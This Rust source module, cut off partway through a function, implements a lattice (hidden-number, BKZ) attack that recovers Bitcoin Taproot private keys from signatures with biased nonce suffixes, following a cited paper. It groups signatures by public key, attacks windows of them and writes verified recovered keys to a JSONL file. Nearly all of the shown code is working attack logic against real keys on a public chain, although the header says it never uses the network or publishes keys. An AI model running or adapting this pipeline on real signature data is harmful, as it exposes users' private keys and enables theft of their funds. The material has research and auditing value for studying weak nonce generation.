//! Fixed-suffix nonce lattice attack (arXiv:2612.18307v1, Section III-C).
//!
//! This module only reads already-collected Parquet shards and writes verified
//! recoveries to a local JSONL file. It never touches the network, builds a
//! transaction, signs, or publishes a key.
//!
//! For each x-only public key, records are grouped contiguously and sorted by
//! `(height, txid, input_index)`. A window of `m` signatures is turned into the
//! hidden-number equations
//!
//! ```text
//! s_i = k_i + e_i * d (mod n),   k_i = 2^b * k'_i + c,   0 <= k'_i < 2^(256-b)
//! ```
//!
//! where `c = 0` is a zero suffix and `c != 0` is a fixed common suffix. The
//! equations are reduced with the fixed-point BKZ backend. Every extracted
//! scalar is checked on the curve (`dG == Q`) before it can reach the JSONL
//! writer.

mod backend;
mod checkpoint;
mod jsonl;

pub use backend::BackendConfig;
pub use jsonl::LatticeFinding;

use crate::model::Record;
use crate::recovery::reader::{discover_input_files, ReaderStats};
use crate::recovery::scalar::{challenge, scalar_to_bytes};
use anyhow::{bail, Context, Result};
use checkpoint::Checkpoint;
use jsonl::LatticeJsonlWriter;
use num_bigint::{BigInt, Sign};
use num_integer::Integer;
use num_traits::{One, Signed, ToPrimitive, Zero};
use parquet::arrow::arrow_reader::ParquetRecordBatchReaderBuilder;
use rayon::prelude::*;
use secp256k1::{All, Parity, PublicKey, Secp256k1, SecretKey, VerifyOnly, XOnlyPublicKey};
use std::cmp::min;
use std::collections::{HashMap, HashSet};
use std::fs::File;
use std::path::{Path, PathBuf};
use std::sync::atomic::{AtomicBool, AtomicU64, AtomicUsize, Ordering};
use std::sync::Mutex;
use std::time::{Duration, Instant};

const READ_BATCH_SIZE: usize = 65_536;
const CHECKPOINT_KEY_INTERVAL: usize = 100;
const CHECKPOINT_TIME_INTERVAL: Duration = Duration::from_secs(5 * 60);
const DEFAULT_MAX_WINDOWS: usize = 4096;

/// Paper calibration for secp256k1 zero-suffix nonces:
/// `x = b_min - log2(n) / m_min` with `b_min = 6` and `m_min = 52`.
/// `log2(n)` is 256 to f64 precision for the secp256k1 order, so this yields
/// `m(6) = 52`, `m(7) = 44`, and `m(8) = 37`.
pub const DEFAULT_X_CALIB: f64 = 6.0 - 256.0 / 52.0;

#[derive(Debug, Clone)]
pub struct LatticeOptions {
    /// A single Parquet file or a directory of `shard_*.parquet`.
    pub input: PathBuf,
    /// Append-only JSONL destination for verified keys.
    pub out_jsonl: PathBuf,
    /// Zero-suffix bias widths to try. Thresholds that need the same number of
    /// signatures are collapsed to the smallest width, which covers the larger
    /// zero-suffix bias.
    pub bias_bits: Vec<u32>,
    /// Binary fixed low-bit patterns for common-suffix attacks. The width is
    /// the string length; e.g. `000001` means `k = 2^6 * k' + 1`.
    pub bias_suffixes: Vec<String>,
    pub bkz_block_size: usize,
    /// Use the disjoint windows `[0,m), [m,2m), ...` from Section III-E;
    /// otherwise only records `0..m` are attacked.
    pub stepping: bool,
    /// Worker threads; 0 means all available cores.
    pub threads: usize,
    pub checkpoint: PathBuf,
    pub resume: bool,
    pub x_calib: f64,
    /// Retained for command-line compatibility. Disjoint windows are not
    /// capped: the paper partitions the whole signature history.
    pub max_windows: usize,
    /// Reduction tours; exposed for tests and for operators on slow hosts.
    pub bkz_tours: usize,
    pub max_nodes: u64,
}

impl Default for LatticeOptions {
    fn default() -> Self {
        Self {
            input: PathBuf::from("./out/parquet"),
            out_jsonl: PathBuf::from("./out/found_lattice.jsonl"),
            bias_bits: vec![6, 7, 8],
            bias_suffixes: vec!["000001".to_string()],
            bkz_block_size: 20,
            stepping: true,
            threads: 0,
            checkpoint: PathBuf::from("./progress.json"),
            resume: false,
            x_calib: DEFAULT_X_CALIB,
            max_windows: DEFAULT_MAX_WINDOWS,
            bkz_tours: 8,
            max_nodes: 2_000_000,
        }
    }
}

#[derive(Debug, Clone, Default)]
pub struct LatticeSummary {
    /// Parquet rows read during this run (including non-keypath rows).
    pub rows_read: u64,
    /// Keypath records delivered during this run.
    pub keypath_records: u64,
    /// Processed keys, cumulative across resume.
    pub keys_processed: u64,
    /// Keys with at least the minimum sample count, cumulative.
    pub keys_attacked: u64,
    /// Keys skipped because they could not reach `m` for 8 bias bits.
    pub skipped_short: u64,
    /// Keys skipped because a checkpoint already covered them.
    pub skipped_resume: u64,
    /// Verified findings written, cumulative.
    pub findings: u64,
    /// Candidate scalars rejected by `dG == Q`.
    pub false_positives: u64,
    /// Lattice reductions attempted.
    pub attacks: u64,
    /// Keys whose reduction failed unexpectedly.
    pub failed_keys: u64,
    /// Keypath rows dropped because BIP340 verification failed.
    pub invalid_records: u64,
    pub elapsed: Duration,
}

/// `m = ceil(log2(n) / (b - x_calib))` for secp256k1.
///
/// The default calibration is `DEFAULT_X_CALIB`, derived from the paper's
/// `x = b_min - log2(n) / m_min` with `b_min = 6` and `m_min = 52`, giving
/// 52/44/37 signatures for 6/7/8 zero bits. Other curves or bias shapes need
/// their own calibration; this is why the numerator is derived from the curve
/// order rather than being hardcoded.
pub fn m_for_bias(bias_bits: u32, x_calib: f64) -> Option<usize> {
    let order = BigInt::from_bytes_be(Sign::Plus, &secp256k1::constants::CURVE_ORDER);
    m_for_bias_with_order(bias_bits, x_calib, &order)
}

/// Threshold for an explicit group order. Exposed for tests and for source
/// adapters that use a different curve.
pub fn m_for_bias_with_order(bias_bits: u32, x_calib: f64, order: &BigInt) -> Option<usize> {
    let denominator = f64::from(bias_bits) - x_calib;
    if denominator.is_nan() || denominator <= 0.0 || order <= &BigInt::zero() {
        return None;
    }
    let m = (log2_bigint(order) / denominator).ceil();
    if !m.is_finite() || m < 1.0 || m > usize::MAX as f64 {
        return None;
    }
    Some(m as usize)
}

fn log2_bigint(value: &BigInt) -> f64 {
    debug_assert!(value > &BigInt::zero());
    let bits = value.bits();
    let shift = bits.saturating_sub(53);
    let top = (value >> shift).to_f64().unwrap_or(1.0);
    top.log2() + shift as f64
}

/// Collapse equal thresholds to the smallest bias that covers them and order
/// the remaining attacks by increasing sample requirement.
///
/// A bias of `b` zero bits also covers a larger `b'` in the sense that every
/// nonce with `b'` zero bits has `b` zero bits, so when `m(b) == m(b')` only
/// the smaller bias is useful.
pub fn scheduled_biases(biases: &[u32], x_calib: f64) -> Vec<(u32, usize)> {
    let mut scheduled: Vec<(u32, usize)> = biases
        .iter()
        .filter_map(|&bias| m_for_bias(bias, x_calib).map(|m| (bias, m)))
        .collect();
    scheduled.sort_unstable_by(|a, b| a.1.cmp(&b.1).then_with(|| a.0.cmp(&b.0)));
    scheduled.dedup_by_key(|(_, m)| *m);
    scheduled
}

#[derive(Debug, Clone, PartialEq, Eq)]
struct CommonSuffix {
    bits: u32,
    value: BigInt,
    binary: String,
}

impl CommonSuffix {
    fn is_zero(&self) -> bool {
        self.value.is_zero()
    }
}

fn parse_common_suffix(text: &str) -> Result<CommonSuffix> {
    if text.is_empty() {
        bail!("--bias-suffix patterns must not be empty");
    }
    if text.len() > 255 {
        bail!("--bias-suffix pattern '{text}' must be at most 255 bits wide");
    }
    let mut value = BigInt::zero();
    for byte in text.bytes() {
        value <<= 1u32;
        match byte {
            b'0' => {}
            b'1' => value += BigInt::one(),
            _ => bail!("--bias-suffix pattern '{text}' must contain only binary digits 0 and 1"),
        }
    }
    Ok(CommonSuffix {
        bits: text.len() as u32,
        value,
        binary: text.to_string(),
    })
}

fn parse_common_suffixes(patterns: &[String]) -> Result<Vec<CommonSuffix>> {
    let mut parsed = Vec::with_capacity(patterns.len());
    for text in patterns {
        parsed.push(parse_common_suffix(text)?);
    }
    parsed.sort_unstable_by(|a, b| {
        a.bits
            .cmp(&b.bits)
            .then_with(|| a.value.cmp(&b.value))
            .then_with(|| a.binary.cmp(&b.binary))
    });
    parsed.dedup_by(|a, b| a.bits == b.bits && a.value == b.value);
    Ok(parsed)
}

#[derive(Debug, Clone)]
struct ScheduledCommonSuffix {
    pattern: CommonSuffix,
    m: usize,
}

fn scheduled_common_suffixes(
    patterns: &[CommonSuffix],
    x_calib: f64,
) -> Result<Vec<ScheduledCommonSuffix>> {
    let mut scheduled = Vec::new();
    for pattern in patterns {
        if pattern.is_zero() {
            continue;
        }
        let Some(m) = m_for_bias(pattern.bits, x_calib) else {
            bail!(
                "--bias-suffix {} is not above --x-calib {}",
                pattern.binary,
                x_calib
            );
        };
        scheduled.push(ScheduledCommonSuffix {
            pattern: pattern.clone(),
            m,
        });
    }
    scheduled.sort_unstable_by(|a, b| {
        a.m.cmp(&b.m)
            .then_with(|| a.pattern.bits.cmp(&b.pattern.bits))
            .then_with(|| a.pattern.value.cmp(&b.pattern.value))
    });
    Ok(scheduled)
}

pub fn run_lattice(opts: &LatticeOptions) -> Result<LatticeSummary> {
    let parsed_suffixes = parse_common_suffixes(&opts.bias_suffixes)?;
    let mut biases = opts.bias_bits.clone();
    for pattern in &parsed_suffixes {
        if pattern.is_zero() {
            biases.push(pattern.bits);
        }
    }
    biases.sort_unstable_by(|a, b| b.cmp(a));
    biases.dedup();
    if biases.is_empty() {
        bail!("--bias-bits must contain at least one value");
    }
    if !opts.x_calib.is_finite() || opts.x_calib <= 0.0 {
        bail!("--x-calib must be a positive finite number");
    }
    for &b in &biases {
        if b == 0 || b >= 256 {
            bail!("bias widths must be in 1..=255");
        }
        if m_for_bias(b, opts.x_calib).is_none() {
            bail!("bias width {b} is not above --x-calib {}", opts.x_calib);
        }
    }
    let common_suffixes = scheduled_common_suffixes(&parsed_suffixes, opts.x_calib)?;
    if opts.bkz_block_size < 2 {
        bail!("--bkz-block-size must be at least 2");
    }
    if opts.bkz_tours == 0 {
        bail!("--bkz-tours must be at least 1");
    }
    if opts.max_nodes == 0 {
        bail!("--max-nodes must be at least 1");
    }
    if opts.max_windows == 0 {
        bail!("--max-windows must be at least 1");
    }
    // The smallest requested threshold is the minimum history length that can
    // be attacked. This keeps the short-key filter aligned with the bias list
    // instead of assuming that 8-bit attacks were requested.
    let mut thresholds: Vec<usize> = scheduled_biases(&biases, opts.x_calib)
        .into_iter()
        .map(|(_, m)| m)
        .collect();
    thresholds.extend(common_suffixes.iter().map(|scheduled| scheduled.m));
    let short_threshold = thresholds
        .into_iter()
        .min()
        .ok_or_else(|| anyhow::anyhow!("x-calib leaves no valid bias thresholds"))?;

    // Validate input before creating or truncating the output.
    let files = discover_shards(&opts.input)?;
    let checkpoint = if opts.resume {
        Checkpoint::load(&opts.checkpoint)
            .with_context(|| format!("loading --checkpoint {}", opts.checkpoint.display()))?
    } else {
        Checkpoint::default()
    };
    let skip_before = if opts.resume {
        Some(checkpoint.shard)
    } else {
        None
    };

    log::info!(
        "lattice plan: input={} files={} out_jsonl={} checkpoint={} resume={}",
        opts.input.display(),
        files.len(),
        opts.out_jsonl.display(),
        opts.checkpoint.display(),
        opts.resume
    );
    log::debug!(
        "input shards: {:?}",
        files
            .iter()
            .map(|shard| {
                shard
                    .path
                    .file_name()
                    .map(|name| name.to_string_lossy().into_owned())
                    .unwrap_or_else(|| shard.path.display().to_string())
            })
            .collect::<Vec<_>>()
    );
    let zero_schedule: Vec<String> = scheduled_biases(&biases, opts.x_calib)
        .into_iter()
        .map(|(bits, m)| {
            let signed = bits
                .checked_sub(1)
                .and_then(|previous| m_for_bias(previous, opts.x_calib));
            match signed {
                Some(signed_m) => format!("b={bits}:m={m}+signed_m={signed_m}"),
                None => format!("b={bits}:m={m}"),
            }
        })
        .collect();
    let common_schedule: Vec<String> = common_suffixes
        .iter()
        .map(|scheduled| {
            format!(
                "{}:b={}:m={}",
                scheduled.pattern.binary, scheduled.pattern.bits, scheduled.m
            )
        })
        .collect();
    log::info!(
        "lattice plan: zero_suffix=[{}] common_suffix=[{}] min_signatures={}",
        zero_schedule.join(", "),
        common_schedule.join(", "),
        short_threshold
    );
    let requested_threads = if opts.threads == 0 {
        "auto".to_string()
    } else {
        opts.threads.to_string()
    };
    log::info!(
        "lattice plan: stepping={} x_calib={:.6} bkz_block_size={} bkz_tours={} max_nodes={} requested_threads={}",
        opts.stepping,
        opts.x_calib,
        opts.bkz_block_size,
        opts.bkz_tours,
        opts.max_nodes,
        requested_threads
    );
    if opts.resume {
        log::info!(
            "resume checkpoint: shard={} keys_processed={} keys_attacked={} attacks={} findings={} skipped_short={}",
            checkpoint.shard,
            checkpoint.keys_processed,
            checkpoint.keys_attacked,
            checkpoint.attacks,
            checkpoint.findings,
            checkpoint.skipped_short
        );
    }

    // A key can occur in more than one shard file when inputs from different
    // sources are combined. Find those keys in a cheap first pass so the main
    // pass can pool their records without retaining the entire corpus.
    let pooled_keys = if files.len() > 1 {
        log::info!(
            "pool scan: scanning {} shard files for keys shared across shards...",
            files.len()
        );
        let pooled = scan_pooled_keys(&files, skip_before)?;
        log::info!("pool scan: found {} pooled keys", pooled.len());
        pooled
    } else {
        HashSet::new()
    };

    let writer = LatticeJsonlWriter::open(&opts.out_jsonl, opts.resume)?;
    if !opts.resume {
        checkpoint.save(&opts.checkpoint)?;
    }

    let pool = build_pool(opts.threads)?;
    let batch_size = (pool.current_num_threads() * 2).clamp(8, 64);
    log::info!(
        "workers: {} (batch_size={})",
        pool.current_num_threads(),
        batch_size
    );
    let secp = Secp256k1::new();
    let verify_secp = Secp256k1::verification_only();
    let n = BigInt::from_bytes_be(Sign::Plus, &secp256k1::constants::CURVE_ORDER);
    let backend_cfg = BackendConfig {
        bkz_block_size: opts.bkz_block_size,
        max_tours: opts.bkz_tours,
        max_nodes: opts.max_nodes,
    };
    let summary = LatticeSummary {
        keys_processed: checkpoint.keys_processed,
        keys_attacked: checkpoint.keys_attacked,
        skipped_short: checkpoint.skipped_short,
        skipped_resume: checkpoint.skipped_resume,
        findings: checkpoint.findings,
        false_positives: checkpoint.false_positives,
        attacks: checkpoint.attacks,
        failed_keys: checkpoint.failed_keys,
        ..LatticeSummary::default()
    };
    let mut analyzer = Analyzer {
        opts,
        biases: &biases,
        common_suffixes: &common_suffixes,
        n: &n,
        backend_cfg,
        pool: &pool,
        secp: &secp,
        writer,
        checkpoint,
        summary,
        pending: Vec::new(),
        batch_size,
        keys_since_save: 0,
        last_save: Instant::now(),
        last_progress: Instant::now(),
        resume_skip: opts.resume,
        short_threshold,
        start: Instant::now(),
    };

    log::info!(
        "scan started: reading shards and grouping key histories ({} shard file(s))",
        files.len()
    );
    let mut current: Option<PendingGroup> = None;
    let mut pooled: HashMap<[u8; 32], PendingGroup> = HashMap::new();
    let (reader_stats, invalid_records) =
        for_each_keypath_batch(&files, skip_before, &verify_secp, |records| {
            for record in records {
                let pubkey = record.pubkey;
                let shard = record.shard;
                if pooled_keys.contains(&pubkey) {
                    pooled
                        .entry(pubkey)
                        .or_insert_with(|| PendingGroup {
                            pubkey,
                            shard,
                            records: Vec::new(),
                        })
                        .records
                        .push(record);
                    continue;
                }
                let same = current
                    .as_ref()
                    .is_some_and(|g| g.pubkey == pubkey && g.shard == shard);
                if !same {
                    if let Some(group) = current.take() {
                        analyzer.accept_group(group)?;
                    }
                    current = Some(PendingGroup {
                        pubkey,
                        shard,
                        records: Vec::new(),
                    });
                }
                if let Some(group) = current.as_mut() {
                    group.records.push(record);
                }
            }
            Ok(())
        })?;
    if let Some(group) = current.take() {
        analyzer.accept_group(group)?;
    }
    let mut pooled: Vec<PendingGroup> = pooled.into_values().collect();
    pooled.sort_unstable_by(|a, b| a.shard.cmp(&b.shard).then_with(|| a.pubkey.cmp(&b.pubkey)));
    for group in pooled {
        analyzer.accept_group(group)?;
    }
    analyzer.flush_pending()?;
    analyzer.summary.rows_read = reader_stats.rows_read;
    analyzer.summary.keypath_records = reader_stats.keypath_records;
    analyzer.summary.invalid_records = invalid_records;
    analyzer.save_checkpoint()?;
    let mut summary = analyzer.summary;
    summary.elapsed = analyzer.start.elapsed();
    Ok(summary)
}

fn build_pool(threads: usize) -> Result<rayon::ThreadPool> {
    let mut builder =
        rayon::ThreadPoolBuilder::new().thread_name(|i| format!("taproot-lattice-{i}"));
    if threads > 0 {
        builder = builder.num_threads(threads);
    }
    builder.build().context("building worker thread pool")
}

#[derive(Debug)]
struct PendingGroup {
    pubkey: [u8; 32],
    shard: u16,
    records: Vec<Record>,
}

#[derive(Debug)]
struct GroupResult {
    pubkey: [u8; 32],
    shard: u16,
    skipped_short: bool,
    finding: Option<LatticeFinding>,
    false_positives: u64,
    attacks: u64,
    elapsed: Duration,
    error: Option<String>,
}

struct Analyzer<'a> {
    opts: &'a LatticeOptions,
    biases: &'a [u32],
    common_suffixes: &'a [ScheduledCommonSuffix],
    n: &'a BigInt,
    backend_cfg: BackendConfig,
    pool: &'a rayon::ThreadPool,
    secp: &'a Secp256k1<All>,
    writer: LatticeJsonlWriter,
    checkpoint: Checkpoint,
    summary: LatticeSummary,
    pending: Vec<PendingGroup>,
    batch_size: usize,
    keys_since_save: usize,
    last_save: Instant,
    last_progress: Instant,
    resume_skip: bool,
    short_threshold: usize,
    start: Instant,
}

impl Analyzer<'_> {
    fn accept_group(&mut self, group: PendingGroup) -> Result<()> {
        if self.resume_skip
            && self
                .checkpoint
                .is_before_or_at(group.shard, &group.pubkey)?
        {
            self.summary.skipped_resume += 1;
            return Ok(());
        }
        self.pending.push(group);
        if self.pending.len() >= self.batch_size {
            self.flush_pending()?;
        }
        Ok(())
    }

    fn flush_pending(&mut self) -> Result<()> {
        if self.pending.is_empty() {
            return Ok(());
        }
        let groups = std::mem::take(&mut self.pending);
        let batch_keys = groups.len();
        let opts = self.opts;
        let biases = self.biases;
        let common_suffixes = self.common_suffixes;
        let n = self.n;
        let secp = self.secp;
        let cfg = self.backend_cfg;
        let short_threshold = self.short_threshold;
        let batch_started = Instant::now();
        log::debug!(
            "batch start: keys={} threads={} total_processed={} total_attacks={} findings={}",
            batch_keys,
            self.pool.current_num_threads(),
            self.summary.keys_processed,
            self.summary.attacks,
            self.summary.findings
        );
        let results: Vec<GroupResult> = self.pool.install(move || {
            groups
                .into_par_iter()
                .map(|group| {
                    analyze_group(
                        group,
                        opts,
                        biases,
                        common_suffixes,
                        n,
                        secp,
                        cfg,
                        short_threshold,
                    )
                })
                .collect()
        });

        for result in results {
            self.record_result(result)?;
        }
        log::debug!(
            "batch done: keys={} elapsed_ms={} total_processed={} attacked={} findings={} attacks={}",
            batch_keys,
            batch_started.elapsed().as_millis(),
            self.summary.keys_processed,
            self.summary.keys_attacked,
            self.summary.findings,
            self.summary.attacks
        );
        Ok(())
    }

    fn record_result(&mut self, result: GroupResult) -> Result<()> {
        self.summary.keys_processed += 1;
        if result.skipped_short {
            self.summary.skipped_short += 1;
        } else {
            self.summary.keys_attacked += 1;
        }
        self.summary.false_positives += result.false_positives;
        self.summary.attacks += result.attacks;
        log::debug!(
            "key result: key={} shard={} skipped_short={} attacks={} false_positives={} found={} elapsed_ms={}",
            short_pubkey(&result.pubkey),
            result.shard,
            result.skipped_short,
            result.attacks,
            result.false_positives,
            result.finding.is_some(),
            result.elapsed.as_millis()
        );
        if let Some(err) = &result.error {
            if result.finding.is_none() {
                self.summary.failed_keys += 1;
                log::warn!("lattice key {} failed: {err}", short_pubkey(&result.pubkey));
            }
        }
        if let Some(finding) = result.finding {
            if self.writer.emit(finding)? {
                self.summary.findings += 1;
            }
        }
        self.checkpoint.mark_processed(result.shard, &result.pubkey);
        self.keys_since_save += 1;
        if self.keys_since_save >= CHECKPOINT_KEY_INTERVAL
            || self.last_save.elapsed() >= CHECKPOINT_TIME_INTERVAL
        {
            self.save_checkpoint()?;
        }
        if self.last_progress.elapsed() >= Duration::from_secs(5) {
            let elapsed = self.start.elapsed();
            let rate = if elapsed.as_secs_f64() > 0.0 {
                self.summary.keys_processed as f64 / elapsed.as_secs_f64()
            } else {
                0.0
            };
            log::info!(
                "progress: keys={} attacked={} short_skipped={} resume_skipped={} findings={} attacks={} false_positives={} failed={} elapsed={:.1}s rate={:.2} keys/s",
                self.summary.keys_processed,
                self.summary.keys_attacked,
                self.summary.skipped_short,
                self.summary.skipped_resume,
                self.summary.findings,
                self.summary.attacks,
                self.summary.false_positives,
                self.summary.failed_keys,
                elapsed.as_secs_f64(),
                rate
            );
            self.last_progress = Instant::now();
        }
        Ok(())
    }

    fn save_checkpoint(&mut self) -> Result<()> {
        self.checkpoint.keys_attacked = self.summary.keys_attacked;
        self.checkpoint.findings = self.summary.findings;
        self.checkpoint.false_positives = self.summary.false_positives;
        self.checkpoint.attacks = self.summary.attacks;
        self.checkpoint.failed_keys = self.summary.failed_keys;
        self.checkpoint.skipped_short = self.summary.skipped_short;
        self.checkpoint.skipped_resume = self.summary.skipped_resume;
        self.checkpoint.save(&self.opts.checkpoint)?;
        self.keys_since_save = 0;
        self.last_save = Instant::now();
        Ok(())
    }
}

fn short_pubkey(pubkey: &[u8; 32]) -> String {
    hex::encode(&pubkey[..8])
}

// The parameters mirror the immutable analyzer state shared by worker tasks.
#[allow(clippy::too_many_arguments)]
fn analyze_group(
    mut group: PendingGroup,
    opts: &LatticeOptions,
    biases: &[u32],
    common_suffixes: &[ScheduledCommonSuffix],
    n: &BigInt,
    secp: &Secp256k1<All>,
    backend_cfg: BackendConfig,
    short_threshold: usize,
) -> GroupResult {
    let key_started = Instant::now();
    let key_id = short_pubkey(&group.pubkey);
    group
        .records
        .sort_by_key(|a| (a.height, a.txid, a.input_index));
    let len = group.records.len();
    if len < short_threshold {
        log::debug!(
            "key {} shard={} sigs={} skipped-short m_min={}",
            key_id,
            group.shard,
            len,
            short_threshold
        );
        return GroupResult {
            pubkey: group.pubkey,
            shard: group.shard,
            skipped_short: true,
            finding: None,
            false_positives: 0,
            attacks: 0,
            elapsed: key_started.elapsed(),
            error: None,
        };
    }

    let zero_log = scheduled_biases(biases, opts.x_calib)
        .into_iter()
        .map(|(bits, m)| format!("b={bits}:m={m}"))
        .collect::<Vec<_>>()
        .join(",");
    let common_log = common_suffixes
        .iter()
        .map(|scheduled| {
            format!(
                "{}:b={}:m={}",
                scheduled.pattern.binary, scheduled.pattern.bits, scheduled.m
            )
        })
        .collect::<Vec<_>>()
        .join(",");
    log::info!(
        "key {} shard={} sigs={} attack-start zero_suffix=[{}] common_suffix=[{}]",
        key_id,
        group.shard,
        len,
        zero_log,
        if common_log.is_empty() {
            "-"
        } else {
            &common_log
        }
    );

    // The challenge e depends on (R_x, Q_x, sighash), not on the bias size.
    let bases: Vec<Option<(BigInt, BigInt)>> = group
        .records
        .iter()
        .map(|record| sample_base(record, n))
        .collect();
    let invalid_samples = bases.iter().filter(|base| base.is_none()).count();
    log::debug!(
        "key {} samples: valid={} invalid={}",
        key_id,
        len - invalid_samples,
        invalid_samples
    );

    let mut false_positives = 0u64;
    let mut attacks = 0u64;
    let mut last_error = None;

    for (bias_bits, m) in scheduled_biases(biases, opts.x_calib) {
        if m > len {
            continue;
        }
        let inv2b = match inv_mod(&(BigInt::one() << bias_bits), n) {
            Ok(v) => v,
            Err(err) => {
                last_error = Some(format!("bias_bits={bias_bits}: {err:#}"));
                continue;
            }
        };
        let x = BigInt::one() << (256 - bias_bits);
        // Canonical zero-suffix nonces live in [0, X). If BIP340 normalized a
        // raw nonce to -2^b k', the hidden value lies in (-X, X), which costs
        // one bit of information. Use the threshold for b-1 bits for that
        // signed model instead of reusing the canonical window size.
        let mut models = vec![(m, false)];
        if let Some(previous) = bias_bits
            .checked_sub(1)
            .and_then(|bias| m_for_bias(bias, opts.x_calib))
        {
            if previous <= len {
                models.push((previous, true));
            }
        }
        for (window_m, signed) in models {
            if window_m > len {
                continue;
            }
            let starts = window_starts(len, window_m, opts.stepping);
            let outcome = run_zero_model(
                &key_id,
                &group,
                &bases,
                secp,
                n,
                opts,
                biases,
                bias_bits,
                window_m,
                signed,
                &x,
                &inv2b,
                starts,
                backend_cfg,
            );
            attacks += outcome.attacks;
            false_positives += outcome.false_positives;
            if let Some(error) = outcome.error {
                last_error = Some(error);
            }
            if let Some(finding) = outcome.finding {
                let elapsed = key_started.elapsed();
                log::info!(
                    "key {} FOUND: shard={} bias_type={} suffix={} bias_bits={} m={} window={} biased_sigs={} history_sigs={} false_positives={} attacks={} elapsed={:.2}s",
                    key_id,
                    group.shard,
                    finding.bias_type,
                    finding.bias_suffix,
                    finding.bias_bits,
                    finding.m,
                    finding.stepping_window_index,
                    finding.biased_signatures,
                    finding.history_signatures,
                    false_positives,
                    attacks,
                    elapsed.as_secs_f64()
                );
                log::info!(
                    "key {} attack-done: found=true attacks={} false_positives={} elapsed={:.2}s",
                    key_id,
                    attacks,
                    false_positives,
                    elapsed.as_secs_f64()
                );
                return GroupResult {
                    pubkey: group.pubkey,
                    shard: group.shard,
                    skipped_short: false,
                    finding: Some(finding),
                    false_positives,
                    attacks,
                    elapsed,
                    error: None,
                };
            }
        }
    }

    for scheduled in common_suffixes {
        let bias_bits = scheduled.pattern.bits;
        let window_m = scheduled.m;
        if window_m > len {
            continue;
        }
        let inv2b = match inv_mod(&(BigInt::one() << bias_bits), n) {
            Ok(v) => v,
            Err(err) => {
                last_error = Some(format!(
                    "bias_suffix={} bits={bias_bits}: {err:#}",
                    scheduled.pattern.binary
                ));
                continue;
            }
        };
        let x = BigInt::one() << (256 - bias_bits);
        let starts = window_starts(len, window_m, opts.stepping);
        let outcome = run_common_model(
            &key_id,
            &group,
            &bases,
            secp,
            n,
            opts,
            &scheduled.pattern,
            window_m,
            &x,
            &inv2b,
            starts,
            backend_cfg,
        );
        attacks += outcome.attacks;
        false_positives += outcome.false_positives;
        if let Some(error) = outcome.error {
            last_error = Some(error);
        }
        if let Some(finding) = outcome.finding {
            let elapsed = key_started.elapsed();
            log::info!(
                "key {} FOUND: shard={} bias_type={} suffix={} bias_bits={} m={} window={} biased_sigs={} history_sigs={} false_positives={} attacks={} elapsed={:.2}s",
                key_id,
                group.shard,
                finding.bias_type,
                finding.bias_suffix,
                finding.bias_bits,
                finding.m,
                finding.stepping_window_index,
                finding.biased_signatures,
                finding.history_signatures,
                false_positives,
                attacks,
                elapsed.as_secs_f64()
            );
            log::info!(
                "key {} attack-done: found=true attacks={} false_positives={} elapsed={:.2}s",
                key_id,
                attacks,
                false_positives,
                elapsed.as_secs_f64()
            );
            return GroupResult {
                pubkey: group.pubkey,
                shard: group.shard,
                skipped_short: false,
                finding: Some(finding),
                false_positives,
                attacks,
                elapsed,
                error: None,
            };
        }
    }

    let elapsed = key_started.elapsed();
    log::info!(
        "key {} attack-done: found=false attacks={} false_positives={} elapsed={:.2}s",
        key_id,
        attacks,
        false_positives,
        elapsed.as_secs_f64()
    );
    GroupResult {
        pubkey: group.pubkey,
        shard: group.shard,
        skipped_short: false,
        finding: None,
        false_positives,
        attacks,
        elapsed,
        error: last_error,
    }
}

struct ModelOutcome {
    finding: Option<LatticeFinding>,
    attacks: u64,
    false_positives: u64,
    error: Option<String>,
}

/// Shared atomic counters for the parallel window attacks of one model.
struct ModelProgress {
    attacks: AtomicU64,
    false_positives: AtomicU64,
    found: AtomicBool,
    last_start: AtomicUsize,
    last_log: Mutex<Instant>,
    error: Mutex<Option<String>>,
}

impl ModelProgress {
    fn new() -> Self {
        Self {
            attacks: AtomicU64::new(0),
            false_positives: AtomicU64::new(0),
            found: AtomicBool::new(false),
            last_start: AtomicUsize::new(0),
            last_log: Mutex::new(Instant::now()),
            error: Mutex::new(None),
        }
    }

    fn note_error(&self, error: String) {
        let mut slot = self
            .error
            .lock()
            .unwrap_or_else(|poisoned| poisoned.into_inner());
        *slot = Some(error);
    }

    fn take_error(&self) -> Option<String> {
        self.error
            .lock()
            .unwrap_or_else(|poisoned| poisoned.into_inner())
            .clone()
    }

    #[allow(clippy::too_many_arguments)]
    fn maybe_log(
        &self,
        key_id: &str,
        bias_type: &str,
        suffix: &str,
        bias_bits: u32,
        m: usize,
        signed: bool,
        model_started: Instant,
    ) {
        let Ok(mut last) = self.last_log.try_lock() else {
            return;
        };
        if last.elapsed() < Duration::from_secs(10) {
            return;
        }
        *last = Instant::now();
        log::info!(
            "model progress: key={} bias_type={} suffix={} bits={} m={} signed={} window={} attacks_done={} false_positives={} elapsed={:.1}s",
            key_id,
            bias_type,
            suffix,
            bias_bits,
            m,
            signed,
            self.last_start.load(Ordering::Relaxed),
            self.attacks.load(Ordering::Relaxed),
            self.false_positives.load(Ordering::Relaxed),
            model_started.elapsed().as_secs_f64()
        );
    }
}

/// Attack every disjoint window of one zero-suffix model concurrently. The
/// caller walks models in the paper's priority order, while windows (which
/// can number in the thousands for a long-lived key) are independent lattice
/// reductions and are distributed over the whole worker pool.
#[allow(clippy::too_many_arguments)]
fn run_zero_model(
    key_id: &str,
    group: &PendingGroup,
    bases: &[Option<(BigInt, BigInt)>],
    secp: &Secp256k1<All>,
    n: &BigInt,
    opts: &LatticeOptions,
    biases: &[u32],
    bias_bits: u32,
    window_m: usize,
    signed: bool,
    x: &BigInt,
    inv2b: &BigInt,
    starts: Vec<usize>,
    backend_cfg: BackendConfig,
) -> ModelOutcome {
    let suffix = "0".repeat(bias_bits as usize);
    log::info!(
        "lattice model: key={} bias_type=zero_suffix suffix={} bits={} m={} signed={} windows={} dim={} x_bits={} bkz_beta={} bkz_tours={} max_nodes={}",
        key_id,
        suffix,
        bias_bits,
        window_m,
        signed,
        starts.len(),
        window_m + 1,
        256 - bias_bits,
        backend_cfg.bkz_block_size,
        backend_cfg.max_tours,
        backend_cfg.max_nodes
    );
    let model_started = Instant::now();
    let progress = ModelProgress::new();
    let finding = starts.into_par_iter().find_map_any(|start| {
        if progress.found.load(Ordering::Relaxed) {
            return None;
        }
        let mut t = Vec::with_capacity(window_m);
        let mut a = Vec::with_capacity(window_m);
        let mut valid = true;
        for base in bases.iter().skip(start).take(window_m) {
            let Some((s, e)) = base else {
                valid = false;
                break;
            };
            t.push(mod_n(&(e * inv2b), n));
            a.push(mod_n(&(s * inv2b), n));
        }
        if !valid {
            log::trace!(
